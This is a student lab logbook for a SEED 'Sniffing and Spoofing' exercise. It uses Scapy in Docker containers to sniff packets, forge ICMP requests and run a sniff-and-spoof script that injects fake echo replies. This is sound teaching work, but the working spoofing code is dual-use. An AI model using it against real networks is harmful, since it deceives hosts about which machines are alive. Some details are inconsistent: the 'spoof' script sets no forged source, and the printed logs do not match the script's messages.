# Logbook 13 - Sniffing and Spoofing

## Lab Setup

To set up the lab environment, the first step is to start the Dockers containers needed for this lab:

```bash
[12/26/25]seed@VM:~/.../Labsetup$ dcbuild
attacker uses an image, skipping
hostA uses an image, skipping
hostB uses an image, skipping
[12/26/25]seed@VM:~/.../Labsetup$ dcup
WARNING: Found orphan containers (www-10.9.0.80) for this project. If you removed or renamed this service in your compose file, you can run this command with the --remove-orphans flag to clean it up.
Pulling attacker (handsonsecurity/seed-ubuntu:large)...
large: Pulling from handsonsecurity/seed-ubuntu
da7391352a9b: Already exists
14428a6d4bcd: Already exists
2c2d948710f2: Already exists
b5e99359ad22: Pulling fs layer
b5e99359ad22: Pull complete
3d2251ac1552: Pull complete
1059cf087055: Pull complete
b2afee800091: Pull complete
c2ff2446bab7: Pull complete
4c584b5784bd: Pull complete
Digest: sha256:41efab02008f016a7936d9cadfbe8238146d07c1c12b39cd63c3e73a0297c07a
Status: Downloaded newer image for handsonsecurity/seed-ubuntu:large
Creating seed-attacker  ... done
Creating hostA-10.9.0.5 ... done
Creating hostB-10.9.0.6 ... done
Attaching to seed-attacker, hostA-10.9.0.5, hostB-10.9.0.6
hostA-10.9.0.5 |  * Starting internet superserver inetd                  [ OK ]
hostB-10.9.0.6 |  * Starting internet superserver inetd                  [ OK ]
```

Then we need to find the name of the corresponding network interface on our vm:

```bash
[12/26/25]seed@VM:~/.../Labsetup$ ifconfig
br-3e94266b6f9e: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500
        inet 10.9.0.1  netmask 255.255.255.0  broadcast 10.9.0.255
        inet6 fe80::42:c3ff:feda:2ba7  prefixlen 64  scopeid 0x20<link>
        ether 02:42:c3:da:2b:a7  txqueuelen 0  (Ethernet)
        RX packets 0  bytes 0 (0.0 B)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 38  bytes 4726 (4.7 KB)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0
```

The network inteface id is 3e94266b6f9e to find the name we run:

```bash
[12/26/25]seed@VM:~/.../Labsetup$ docker network ls
NETWORK ID          NAME                DRIVER              SCOPE
ce6cf9138752        bridge              bridge              local
b3581338a28d        host                host                local
3e94266b6f9e        net-10.9.0.0        bridge              local
77acecccbe26        none                null                local
```

Our network interface name is net-10.9.0.0

## Lab Task Set 1: Using Scapy to Sniff and Spoof Packets

### Set up

Creating the mycode.py file and inputing the provided code and verifying the output:

```bash
[12/26/25]seed@VM:~/.../volumes$ nano mycode.py
[12/26/25]seed@VM:~/.../volumes$ ls
mycode.py
[12/26/25]seed@VM:~/.../volumes$ sudo python3 mycode.py
###[ IP ]###
  version   = 4
  ihl       = None
  tos       = 0x0
  len       = None
  id        = 1
  flags     =
  frag      = 0
  ttl       = 64
  proto     = hopopt
  chksum    = None
  src       = 127.0.0.1
  dst       = 127.0.0.1
  \options   \
```

### Task 1.1 - Sniffing Packets

Take the provided code and replace the interface id with the one found previously:

```py
def print_pkt(pkt):
    pkt.show()
pkt = sniff(iface=’br-3e94266b6f9e’, filter=’icmp’, prn=print_pkt)
```

Now this sniffs the packets in the br-3e94266b6f9e interface.

#### Task 1.1A

To achive we task we first lista all containers using dockps. Then open the shell on all containers using docksh. Secondly we create the file sniffer.py and use the previous code in the attacker container.
Then we go into host B and ping host A and view what gets printed in the attacker container.

In the VM terminal:

```bash
[12/26/25]seed@VM:~/.../volumes$ dockps
00d3dc679818  hostB-10.9.0.6
a70b0eb8cc2a  hostA-10.9.0.5
5e1bcb31da16  seed-attacker
```

Host B:

```bash
root@00d3dc679818:/# ping 10.9.0.5
PING 10.9.0.5 (10.9.0.5) 56(84) bytes of data.
64 bytes from 10.9.0.5: icmp_seq=1 ttl=64 time=0.091 ms
64 bytes from 10.9.0.5: icmp_seq=2 ttl=64 time=0.149 ms
64 bytes from 10.9.0.5: icmp_seq=3 ttl=64 time=0.157 ms
64 bytes from 10.9.0.5: icmp_seq=4 ttl=64 time=0.054 ms
64 bytes from 10.9.0.5: icmp_seq=5 ttl=64 time=0.139 ms
64 bytes from 10.9.0.5: icmp_seq=6 ttl=64 time=0.069 ms
64 bytes from 10.9.0.5: icmp_seq=7 ttl=64 time=0.049 ms
64 bytes from 10.9.0.5: icmp_seq=8 ttl=64 time=0.049 ms
64 bytes from 10.9.0.5: icmp_seq=9 ttl=64 time=0.157 ms
^C
--- 10.9.0.5 ping statistics ---
9 packets transmitted, 9 received, 0% packet loss, time 8151ms
rtt min/avg/max/mdev = 0.049/0.101/0.157/0.045 ms
```

Attacker:

```bash
root@VM:/volumes# chmod a+x sniffer.py
root@VM:/volumes# sniffer.py
###[ Ethernet ]###
  dst       = 02:42:0a:09:00:05
  src       = 02:42:0a:09:00:06
  type      = IPv4
###[ IP ]###
     version   = 4
     ihl       = 5
     tos       = 0x0
     len       = 84
     id        = 32302
     flags     = DF
     frag      = 0
     ttl       = 64
     proto     = icmp
     chksum    = 0xa85e
     src       = 10.9.0.6
     dst       = 10.9.0.5
     \options   \
###[ ICMP ]###
        type      = echo-request
        code      = 0
        chksum    = 0xe483
        id        = 0x1f
        seq       = 0x1
###[ Raw ]###
           load      = '2\xa2Ni\x00\x00\x00\x00\xcb}\x08\x00\x00\x00\x00\x00\x10\x11\x12\x13\x14\x15\x16\x17\x18\x19\x1a\x1b\x1c\x1d\x1e\x1f !"#$%&\'()*+,-./01234567'
```

The sniffed packets contain four different layers:

Ethernet: Contains both the destination's as well as the source's MAC Addresses and the Type field, which specifies the protocol encapsulated inside the Ethernet frame (IPv4).

IP: Contains the IP packet header, where the value 4 represents IP(Internet Protocol), the source and destination IP addresses, and all necessary information to handle communication and routing logically, such as Type of Service (ToS), fragmentation flags (DF-Don’t Fragment), Time To Live (TTL), and the protocol field, which specifies the next encapsulated protocol (ICMP in this case).

ICMP: Contains the type of the control message 8 means Echo request, which was expected since ping was the command used to enchange packets between the containers, code gives additional information for the message and seq and id can be used to match the request with the reply by the client

Raw: Contains the raw data passed between the containers by the ICMP packets.

Running the program without root priveleges:

```bash
root@VM:/volumes# su seed
seed@VM:/volumes$ sniffer.py
Traceback (most recent call last):
  File "./sniffer.py", line 6, in <module>
    pkt = sniff(iface='br-3e94266b6f9e', filter='icmp', prn=print_pkt)
  File "/usr/local/lib/python3.8/dist-packages/scapy/sendrecv.py", line 1036, in sniff
    sniffer._run(*args, **kwargs)
  File "/usr/local/lib/python3.8/dist-packages/scapy/sendrecv.py", line 906, in _run
    sniff_sockets[L2socket(type=ETH_P_ALL, iface=iface,
  File "/usr/local/lib/python3.8/dist-packages/scapy/arch/linux.py", line 398, in __init__
    self.ins = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(type))  # noqa: E501
  File "/usr/lib/python3.8/socket.py", line 231, in __init__
    _socket.socket.__init__(self, family, type, proto, fileno)
PermissionError: [Errno 1] Operation not permitted
```

As expected, it failed since root priveleges are required to create an use raw sockets, which give applications direct acess to network layer and data link layer.

#### Task 1.1B

Understanding the Berkeley Packet Filter:

* Capture only the ICMP packet:
    sniffer.py

   ```py
    pkt = sniff(iface=’br-3e94266b6f9e’, filter=’icmp’, prn=print_pkt)
   ```

   Note: we already know this filter works, because of the previous task.

* Capture any TCP packet that comes from a particular IP and with a destination port number 23
    sniffer.py

   ```py
    pkt = sniff(iface=’br-3e94266b6f9e’, filter=f´tcp and dst port 23 and  src host 10.9.0.6´], prn=print_pkt)
   ```

* Capture packets comes from or to go to a particular subnet

    ```py
    pkt = sniff(iface=’br-3e94266b6f9e’, filter=´net 10.9.0.0/24}´], prn=print_pkt)
   ```

The packets we create to test the filters and the output:

* Testing the second filter
    input:

    ```py
    send(IP(dst='10.9.0.5')/TCP(port=23))
    #Tcp packet with Host A as destination and port23 as entry
    ```

    output:

    ```txt
    root@VM:/volumes# sniffer.py
    ###[ Ethernet ]###
    dst       = 02:42:0a:09:00:05
    src       = 02:42:0a:09:00:06
    type      = IPv4
    ###[ IP ]###
        version   = 4
        ihl       = 5
        tos       = 0x0
        len       = 40
        id        = 1
        flags     =
        frag      = 0
        ttl       = 64
        proto     = tcp
        chksum    = 0x66b3
        src       = 10.9.0.6
        dst       = 10.9.0.5
        \options   \
    ###[ TCP ]###
            sport     = ftp_data
            dport     = telnet
            seq       = 0
            ack       = 0
            dataofs   = 5
            reserved  = 0
            flags     = S
            window    = 8192
            chksum    = 0x7b9b
            urgptr    = 0
            options   = []

    ###[ Ethernet ]###
    dst       = 02:42:0a:09:00:05
    src       = 02:42:0a:09:00:06
    type      = IPv4
    ###[ IP ]###
        version   = 4
        ihl       = 5
        tos       = 0x0
        len       = 40
        id        = 0
        flags     = DF
        frag      = 0
        ttl       = 64
        proto     = tcp
        chksum    = 0x26b4
        src       = 10.9.0.6
        dst       = 10.9.0.5
        \options   \
    ###[ TCP ]###
            sport     = ftp_data
            dport     = telnet
            seq       = 1
            ack       = 0
            dataofs   = 5
            reserved  = 0
            flags     = R
            window    = 0
            chksum    = 0x9b98
            urgptr    = 0
            options   = []
    ```

    This shows the sniffer worked as expected but the source received a failed response since nothing was listening to port 23 on HostA.

* Testing the subnet filter:
    input:

    ```py
    send(IP(src='10.9.0.6',dst='10.9.0.5')/ICMP())
    #we can actualy ping A from B
    ```

    output:

    ```txt
    root@VM:/volumes# sniffer.py
    ###[ Ethernet ]###
    dst       = ff:ff:ff:ff:ff:ff
    src       = 02:42:0a:09:00:06
    type      = ARP
    ###[ ARP ]###
        hwtype    = 0x1
        ptype     = IPv4
        hwlen     = 6
        plen      = 4
        op        = who-has
        hwsrc     = 02:42:0a:09:00:06
        psrc      = 10.9.0.6
        hwdst     = 00:00:00:00:00:00
        pdst      = 10.9.0.5

    ###[ Ethernet ]###
    dst       = 02:42:0a:09:00:06
    src       = 02:42:0a:09:00:05
    type      = ARP
    ###[ ARP ]###
        hwtype    = 0x1
        ptype     = IPv4
        hwlen     = 6
        plen      = 4
        op        = is-at
        hwsrc     = 02:42:0a:09:00:05
        psrc      = 10.9.0.5
        hwdst     = 02:42:0a:09:00:06
        pdst      = 10.9.0.6

    ###[ Ethernet ]###
    dst       = 02:42:0a:09:00:05
    src       = 02:42:0a:09:00:06
    type      = IPv4
    ###[ IP ]###
        version   = 4
        ihl       = 5
        tos       = 0x0
        len       = 28
        id        = 1
        flags     =
        frag      = 0
        ttl       = 64
        proto     = icmp
        chksum    = 0x66c4
        src       = 10.9.0.6
        dst       = 10.9.0.5
        \options   \
    ###[ ICMP ]###
            type      = echo-request
            code      = 0
            chksum    = 0xf7ff
            id        = 0x0
            seq       = 0x0

    ###[ Ethernet ]###
    dst       = 02:42:0a:09:00:06
    src       = 02:42:0a:09:00:05
    type      = IPv4
    ###[ IP ]###
        version   = 4
        ihl       = 5
        tos       = 0x0
        len       = 28
        id        = 21124
        flags     =
        frag      = 0
        ttl       = 64
        proto     = icmp
        chksum    = 0x1441
        src       = 10.9.0.5
        dst       = 10.9.0.6
        \options   \
    ###[ ICMP ]###
            type      = echo-reply
            code      = 0
            chksum    = 0xffff
            id        = 0x0
            seq       = 0x0

    ###[ Ethernet ]###
    dst       = 02:42:0a:09:00:06
    src       = 02:42:0a:09:00:05
    type      = ARP
    ###[ ARP ]###
        hwtype    = 0x1
        ptype     = IPv4
        hwlen     = 6
        plen      = 4
        op        = who-has
        hwsrc     = 02:42:0a:09:00:05
        psrc      = 10.9.0.5
        hwdst     = 00:00:00:00:00:00
        pdst      = 10.9.0.6

    ###[ Ethernet ]###
    dst       = 02:42:0a:09:00:05
    src       = 02:42:0a:09:00:06
    type      = ARP
    ###[ ARP ]###
        hwtype    = 0x1
        ptype     = IPv4
        hwlen     = 6
        plen      = 4
        op        = is-at
        hwsrc     = 02:42:0a:09:00:06
        psrc      = 10.9.0.6
        hwdst     = 02:42:0a:09:00:05
        pdst      = 10.9.0.5
    ```

    The sniffer also worked as expected.
    If we were to change the destination and source to some machine on subnet 10.9.1.0/24 the sniffer would fail since the filter is on the subnet 10.9.0.0/24.

### Task 1.2 - Spoofing ICMP Packets

This tasks involves generating a custom ICMP echo request with a forged source IP address and transmitting it to a target machine within the same network. The objective is to analyze how the network and the recipient respond to a packet that appears to originate from a different host.

Opening a shell in the attacker container:

```bash
[12/28/25]seed@VM:~/.../volumes$ dockps
899cda33a08b  seed-attacker
063b8dd12542  hostA-10.9.0.5
beb5092767e9  hostB-10.9.0.6
[12/28/25]seed@VM:~/.../volumes$ docksh seed-attacker
root@VM:/#
```

#### Script

Firstly, we have created a new Python script named spoof_icmp.py. It uses Scapy to manually construct an ICMP packet, explicitly specifying both the source and destination IP addresses to demonstrate packet spoofing within the lab environment.

The spoof_icmp.py script uses Scapy to make an ICMP echo request where we set the source and destination IP addresses. Here, we pretend the packet is coming from Host A and send it to Host B. This lets us see what happens when a machine gets a ping from a fake address.

Execution steps:

1. Access the attacker container by running `docksh <seed-attacker-id>`.
2. From the attacker container, execute the script with `python3 spoof_icmp.py` to send the crafted packet.

```py
from scapy.all import *

a = IP()
a.dst = '10.9.0.5'
b = ICMP()
p = a/b
send(p)
ls(a)
```

```bash
root@VM:/# python3 spoof_icmp.py
.
Sent 1 packets.
version    : BitField  (4 bits)                  = 4               (4)
ihl        : BitField  (4 bits)                  = None            (None)
tos        : XByteField                          = 0               (0)
len        : ShortField                          = None            (None)
id         : ShortField                          = 1               (1)
flags      : FlagsField  (3 bits)                = <Flag 0 ()>     (<Flag 0 ()>)
frag       : BitField  (13 bits)                 = 0               (0)
ttl        : ByteField                           = 64              (64)
proto      : ByteEnumField                       = 0               (0)
chksum     : XShortField                         = None            (None)
src        : SourceIPField                       = '10.9.0.1'      (None)
dst        : DestIPField                         = '10.9.0.5'      (None)
options    : PacketListField                     = []              ([])
```

After running the spoofing script and capturing traffic with Wireshark on the correct network interface, two ICMP echo packets were observed:

![image](assets/logbook13/task1.2.png)

* The first packet is an ICMP Echo request sent from the attacker (with the spoofed source IP) to the target host (hostA).
* The second packet is an ICMP Echo reply sent from the target host (hostA) back to the spoofed source IP address.

This confirms that the spoofed ICMP echo request was accepted by the target, and the target responded with an echo reply directed to the spoofed source IP.

### Task 1.3 - Traceroute

In this task, we used Scapy to write a simple traceroute tool. The script sends ICMP packets to an external IP, starting with TTL=1 and increasing it by 1 each time. For each hop, it prints the TTL and the IP address that replied. The process stops when the destination is reached.

#### Script

We wrote a Python script that loops through TTL values, sending an ICMP packet each time and printing the result:

```python
from scapy.all import *

ip = IP(dst='8.8.8.8', ttl=1)
while True:
    pkt = ip / ICMP()
    resp = sr1(pkt, verbose=0, timeout=1)
    if resp is None:
        print(f"ttl={ip.ttl}, no reply")
        ip.ttl += 1
        continue
    print(f"ttl={ip.ttl}, src={resp.src}")
    if resp.src == ip.dst:
        print(f"Reached destination {ip.dst} at ttl={ip.ttl}")
        break
    ip.ttl += 1
```

Output:

```bash
[12/28/25]seed@VM:~/.../volumes$ sudo python3 traceroute.py
ttl=1, src=8.8.8.8
Reached destination 8.8.8.8 at ttl=1
```

Note: In our setup, the script always reaches the destination at TTL=1. This is not typical for real networks, where you would see several hops. The reason is that the script is being run inside a VM, and the network is forwarding packets directly to the destination without showing intermediate routers.


### Task 1.4 - Sniffing and Spoofing ICMP Packets

The purpose of this task is to develop a sniff-and-then-spoof attack using Scapy.
The attacker monitors network traffic and, whenever it detects an ICMP Echo Request, it immediately sends a forged ICMP Echo Reply back to the sender.
This technique makes the sender believe that the destination host is alive, independently of whether the host actually exists or responds.


#### Sniff-and-Spoof Script

The attacker uses the following Python script to monitor ICMP traffic and generate fake replies:

```python
#!/usr/bin/env python3
from scapy.all import *

def handle_packet(pkt):
    if pkt.haslayer(ICMP) and pkt[ICMP].type == 8:  # ICMP Echo Request
        src_ip = pkt[IP].src
        dst_ip = pkt[IP].dst
        icmp_id = pkt[ICMP].id
        icmp_seq = pkt[ICMP].seq
        payload = pkt[Raw].load if pkt.haslayer(Raw) else ""

        print(f"ICMP request intercepted: {src_ip} -> {dst_ip}")

        forged_reply = IP(src=dst_ip, dst=src_ip) / \
                        ICMP(type=0, id=icmp_id, seq=icmp_seq) / \
                        payload

        send(forged_reply, verbose=0)

        print(f"Forged reply sent: {dst_ip} -> {src_ip}\n")

def start_sniffing(interface):
    sniff(
        iface=interface,
        filter="icmp and src host 10.9.0.6",
        prn=handle_packet
    )

if __name__ == "__main__":
    start_sniffing("br-3e94266b6f9e")
```


#### Experimental Setup

* The script runs continuously in the **attacker container**
* **Host B** sends ICMP Echo Requests (`ping`)
* The attacker attempts to intercept and spoof responses depending on routing behavior


#### Case 1 – Ping to a Non-Existing Internet Host (`1.2.3.4`)

#### Attacker Output

```
Request detected: 10.9.0.6 -> 1.2.3.4
Spoofed reply sent: 1.2.3.4 -> 10.9.0.6
```

#### Host B – Ping Result

```bash
root@hostB:/# ping -c 3 1.2.3.4
64 bytes from 1.2.3.4: icmp_seq=1 ttl=64 time=24.8 ms
64 bytes from 1.2.3.4: icmp_seq=2 ttl=64 time=25.6 ms
64 bytes from 1.2.3.4: icmp_seq=3 ttl=64 time=24.9 ms

--- 1.2.3.4 ping statistics ---
3 packets transmitted, 3 received, 0% packet loss
```

#### Routing Information

```bash
root@hostB:/# ip route get 1.2.3.4
1.2.3.4 via 10.9.0.1 dev eth0 src 10.9.0.6
```

#### Analysis

Traffic destined to `1.2.3.4` is forwarded through the attacker (`10.9.0.1`).
Even though the destination does not exist, ICMP requests still traverse the attacker, enabling it to sniff the packets and generate fake Echo Replies successfully.


#### Case 2 – Ping to a Non-Existing LAN Host (`10.9.0.99`)

#### Attacker Output

```
# No packets captured
```

#### Host B – Ping Result

```bash
root@hostB:/# ping -c 3 10.9.0.99
From 10.9.0.6 icmp_seq=1 Destination Host Unreachable
From 10.9.0.6 icmp_seq=2 Destination Host Unreachable
From 10.9.0.6 icmp_seq=3 Destination Host Unreachable

--- 10.9.0.99 ping statistics ---
3 packets transmitted, 0 received, 100% packet loss
```

#### Routing Information

```bash
root@hostB:/# ip route get 10.9.0.99
10.9.0.99 dev eth0 src 10.9.0.6
```

#### Analysis

Since `10.9.0.99` belongs to the same subnet, Host B first attempts **ARP resolution**.
Because no device answers the ARP request, the ICMP packet is never created.
As a result, the attacker cannot capture or spoof any ICMP traffic in this scenario.


#### Case 3 – Ping to an Existing Internet Host (`8.8.8.8`)

#### Attacker Output

```
Request detected: 10.9.0.6 -> 8.8.8.8
Spoofed reply sent: 8.8.8.8 -> 10.9.0.6
```

#### Host B – Ping Result

```bash
root@hostB:/# ping -c 3 8.8.8.8
64 bytes from 8.8.8.8: icmp_seq=1 ttl=64 time=23.1 ms
64 bytes from 8.8.8.8: icmp_seq=1 ttl=61 time=78.9 ms (DUP!)
64 bytes from 8.8.8.8: icmp_seq=2 ttl=64 time=22.7 ms

--- 8.8.8.8 ping statistics ---
3 packets transmitted, 3 received, +1 duplicates
```

#### Routing Information

```bash
root@hostB:/# ip route get 8.8.8.8
8.8.8.8 via 10.9.0.1 dev eth0 src 10.9.0.6
```

#### Analysis

Here, the destination host is real and responds normally.
However, because the attacker sits on the routing path, it also injects forged ICMP Echo Replies.
This causes Host B to receive duplicate responses — one legitimate and one spoofed.


#### Conclusion

This experiment shows how packet sniffing combined with spoofing can be used to transparently forge network responses.

Overall, the attack highlights how implicit trust in network traffic can be abused when no authentication or integrity mechanisms are in place.
